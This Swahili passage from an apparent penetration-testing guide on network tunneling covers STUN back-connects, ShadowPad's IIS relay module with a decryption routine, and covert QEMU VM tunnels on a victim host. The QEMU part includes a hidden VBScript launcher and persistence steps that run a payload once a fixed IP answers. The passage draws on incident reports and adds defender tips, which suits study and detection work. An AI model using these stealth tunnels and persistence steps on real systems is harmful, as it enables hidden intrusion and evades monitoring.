Amri iliyo hapo juu huchapisha lango **8080** la mashine ya mwathiriwa kama **attacker_ip:9000** kwa kutumia kiteja cha kawaida cha OpenSSH, huku `frps` ikitoa huduma ya lango.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Miunganisho ya UDP ya kurudi kwa usaidizi wa STUN

Maombi ya STUN Binding yanayotumwa kutoka kwenye soketi ya UDP yanaweza kufichua anwani yake ya IP na mlango unaoonekana kwa seva, huku trafiki ya mara kwa mara ikiweka hai ufungamanisho wa NAT. Seva ya umma ya STUN si relay ya pakiti za udhibiti za aina yoyote.<sup>[[60]](#references)</sup> Muundo mmoja wa muunganisho wa kurudi uliochanganuliwa ulihifadhi soketi ileile ya UDP kwa datagramu fupi ya udhibiti, kisha ukatumia *muunganisho tofauti wa TCP wa kutoka nje* kupakua na kutekeleza amri baada ya kichocheo kufika.<sup>[[59]](#references)</sup>

Ili kupokea pakiti ya UDP ya kidhibiti, muundo bado unahitaji kushiriki ramani ya muunganisho na kidhibiti hicho na kutimiza sera ya uchujaji ya NAT. Uchujaji unaotegemea anwani au mlango unaweza kukubali majibu kutoka kwa seva ya STUN lakini ukatupa pakiti kutoka kwenye kituo kingine.<sup>[[60]](#references)[[61]](#references)</sup> Njia ya kukutana ya programu hasidi ya nyuma iliyochanganuliwa haikuthibitishwa, kwa hiyo majibu ya STUN yaliyofaulu pekee hayathibitishi kwamba chaneli yake ya udhibiti inaweza kufikiwa.<sup>[[59]](#references)</sup> Kwa itifaki tofauti yenye njia dhahiri ya kukutana na chaguo mbadala la relay, tazama [upitishaji wa NAT wa kamera za PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Vichuguu fiche vinavyofichika vinavyotumia VM kupitia QEMU

Mitandao ya QEMU katika hali ya mtumiaji haihitaji haki za root au msimamizi kwa mtandao pepe, na `-netdev user,hostfwd=...` huelekeza TCP, UDP, au miunganisho ya UNIX kutoka kwa mashine mwenyeji hadi kwenye mashine mgeni.<sup>[[51]](#references)</sup> TrustedSec iliandika kuhusu VM ya Tiny Core ya QEMU na jaribio la kuanzisha handaki la SSH la kurudi nyuma katika tukio ambalo EDR inayolenga mashine mwenyeji ingeweza kukosa shughuli ndani ya mashine mgeni.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Amri fupi ya mstari mmoja

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Amri iliyo hapo juu huanzisha mashine mgeni ya **Tiny Core Linux** yenye kumbukumbu ya mashine mgeni ya MiB 256 na picha ya diski ya qcow2; picha ya diski si diski iliyo kwenye RAM.
• Lango la **2222/tcp** kwenye mashine mwenyeji ya Windows huelekezwa kwa uwazi hadi **22/tcp** ndani ya mashine mgeni.  
• Kwa mtazamo wa mshambuliaji, lengwa hufichua tu lango la 2222; pakiti zozote zinazolifikia hushughulikiwa na seva ya SSH inayoendeshwa ndani ya VM.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Kuanzisha kwa siri kupitia VBScript

TrustedSec iliona uzinduzi wa QEMU unaoendeshwa na VBS na picha za Tiny Core katika tukio lililotajwa hapo juu.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Kuendesha hati kwa kutumia `cscript.exe //B update.vbs` huficha dirisha.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Uendelevu ndani ya mashine mgeni

Tukio lililotajwa linaeleza uendelevu katika mashine mgeni ya Tiny Core isiyohifadhi hali kupitia `/opt/bootlocal.sh` na `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Weka mzigo wa malipo kwenye `/opt/123.out`  
2. Ongeza kwenye `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Ongeza `home/tc` na `opt` kwenye `/opt/filetool.lst` ili mzigo wa malipo ujumuishwe kwenye `mydata.tgz` wakati wa kuzima.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Mazingatio ya telemetry

• Mashine mwenyeji bado hufichua mchakato wa QEMU, picha ya qcow2 na kisikilizaji chochote kilichoelekezwa kutoka kwa mashine mwenyeji.
• Uchunguzi wa michakato kwenye mashine mwenyeji pekee huenda usichunguze michakato ya mashine mgeni, lakini uhalisia pepe hauhakikishi kukwepa utambuzi; telemetry ya mtandao, QEMU na picha bado inaweza kuifichua.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Vidokezo kwa watetezi

• Toa arifa kuhusu **jozi za QEMU/VirtualBox/KVM zisizotarajiwa** katika njia zinazoweza kuandikiwa na mtumiaji.  
• Zuia miunganisho ya nje inayoanzishwa na `qemu-system*.exe`.  
• Tafuta milango nadra ya kusikiliza (2222, 10022, …) inayofungamana mara tu baada ya QEMU kuanzishwa.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Nodi za relay za IIS/HTTP.sys kupitia `HttpAddUrl` (ShadowPad)

Check Point inaeleza moduli ya IIS ya ShadowPad kuwa inageuza seva za wavuti za ukingo zilizoathiriwa kuwa nodi za mlango wa nyuma na relay kwa kufunga viambishi awali vya URL kupitia `HttpAddUrl`.<sup>[[3]](#references)</sup>

Ripoti hiyo hiyo inaeleza mipangilio chaguomsingi, visikilizaji vya wildcard, usimbuaji wa pakiti, foleni za relay na telemetry ya utatuzi, vilivyofupishwa hapa chini.<sup>[[3]](#references)</sup>

* **Mipangilio chaguomsingi** – ikiwa usanidi wa JSON wa moduli haujumuishi thamani, moduli hutumia mipangilio chaguomsingi ya IIS inayoaminika (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Hivyo, IIS hujibu trafiki isiyo hasidi kwa chapa sahihi.
* **Uingiliaji wa wildcard** – waendeshaji hutoa orodha iliyotenganishwa kwa nusukoloni ya viambishi awali vya URL (wildcard katika seva pangishi na njia). Moduli huita `HttpAddUrl` kwa kila ingizo, kwa hiyo HTTP.sys huelekeza maombi yanayolingana kwa kidhibiti hasidi; maombi yasiyolingana hurudi kwenye utendaji wa kawaida wa IIS.
* **Usimbuaji wa pakiti ya kwanza** – baiti mbili za kwanza za mwili wa ombi hubeba mbegu ya PRNG maalum ya biti 32. Kila baiti inayofuata hupitishwa kwenye XOR kwa mfululizo wa funguo unaozalishwa kabla ya uchanganuzi wa itifaki:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Uratibu wa relay** – moduli hudumisha orodha mbili: “seva” (nodi za juu) na “wateja” (implant za chini). Maingizo huondolewa ikiwa hakuna ujumbe wa mapigo ya moyo unaopokelewa ndani ya takriban sekunde 30. Orodha zote mbili zinapokuwa na vipengee, huunganisha seva ya kwanza iliyo katika hali nzuri na mteja wa kwanza aliye katika hali nzuri, kisha hupitisha baiti kati ya soketi zao hadi upande mmoja ufunge.
* **Telemetry ya utatuzi** – uwekaji kumbukumbu wa hiari huhifadhi anwani ya IP ya chanzo, anwani ya IP ya lengwa na jumla ya baiti zilizopitishwa kwa kila muunganisho. Wachunguzi walitumia vidokezo hivyo kujenga upya mtandao wa ShadowPad uliokuwa umeenea kwa wahasiriwa wengi.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Zana nyingine za kuchunguza

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kujificha kwenye Vivuli: Vichuguu Fiche kupitia Uvirtualishaji wa QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Utafiti wa Check Point – Kabla ya ToolShell: Kuchunguza Operesheni za Awali za Storm-2603 za Ukombozi](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Ndani ya Ink Dragon: Kufichua Mtandao wa Relay na Jinsi Operesheni Fiche ya Mashambulizi Inavyofanya Kazi](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [README ya Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Mwongozo wa Marejeleo wa Nmap: Kukwepa Vizuizi vya Firewall/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Mwongozo wa ssh wa OpenBSD](https://man.openbsd.org/ssh)
- [7] [Mwongozo wa sshd_config wa OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Maelezo ya toleo la OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [README ya sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Kutumia Metasploit kwa uelekezaji kupitia nodi nyingine](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Hati za moduli ya socks_proxy ya Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Hati za moduli ya autoroute ya Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: Proksi ya SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: Usambazaji wa mlango wa kurudi nyuma](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [README ya reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [README ya Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Mwongozo wa kuanza haraka wa Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Visikilizaji vya Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Localhost ya Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README ya rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [mwongozo wa socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [mwongozo wa PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [chaguo za mstari wa amri za PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [amri ya Microsoft netsh interface portproxy](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README ya SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [hati za Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [Kanuni za Proxification za Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [mwongozo wa OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README ya YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README ya iodine](https://code.kryo.se/iodine/README.html)
- [32] [README ya dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README ya dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README ya proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Majina ya Vikoa - Utekelezaji na Uainishaji](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README ya ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [CLI ya Agent ya ngrok](https://ngrok.com/docs/agent/cli)
- [40] [Kiolesura cha Ukaguzi wa Wavuti cha ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [wapangishaji pepe wa ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [Usanidi wa Agent ya ngrok v2](https://ngrok.com/docs/agent/config/v2)
- [43] [muhtasari wa Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Vigezo vya asili vya Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Usanidi wa Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Faili ya usanidi ya Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Vigezo vya kuendesha Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Dhana za frp](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Lango la SSH Tunnel la frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Hati za mtandao za QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README ya wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Hifadhi ya msimbo chanzo ya NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: Tailnet inayoelekezwa kupitia CDN kutoka kwa BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Amri za CLI za Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer na matumizi ya tunneling](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - Mlango wa nyuma wa ClingSTUN wa Linux hutumia vibaya miundombinu ya umma ya STUN](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Huduma za Kupitia NAT kwa Vikao (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Mahitaji ya Tabia ya NAT kwa UDP ya Unicast](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [README ya Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Programu hasidi ya Kothamine hutumia tailcat ya Tailscale kukwepa ugunduzi wa mtandao](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [README ya Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Usanidi wa Yggdrasil: kuunganisha kwa rika](https://yggdrasil-network.github.io/configuration.html)
- [66] [Maswali Yanayoulizwa Mara kwa Mara kuhusu Yggdrasil: kutokujulikana na kuunganisha rika](https://yggdrasil-network.github.io/faq.html)
- [67] [Utafiti wa ESET: Mlango wa nyuma wa MythicRatatoskr unaotumia Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - Si Kila Kinachong'aa ni Dhahabu](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
